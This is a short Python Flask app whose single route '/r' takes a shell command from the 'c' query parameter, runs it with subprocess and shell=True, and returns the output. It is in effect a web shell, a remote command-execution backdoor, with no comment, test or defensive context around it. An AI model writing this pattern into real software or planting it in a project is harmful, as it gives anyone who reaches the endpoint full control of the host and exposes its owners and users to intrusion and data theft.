import subprocess
from flask import Flask, request
app = Flask(__name__)
@app.route("/r")
def r():
    return subprocess.check_output(request.args.get("c"), shell=True)
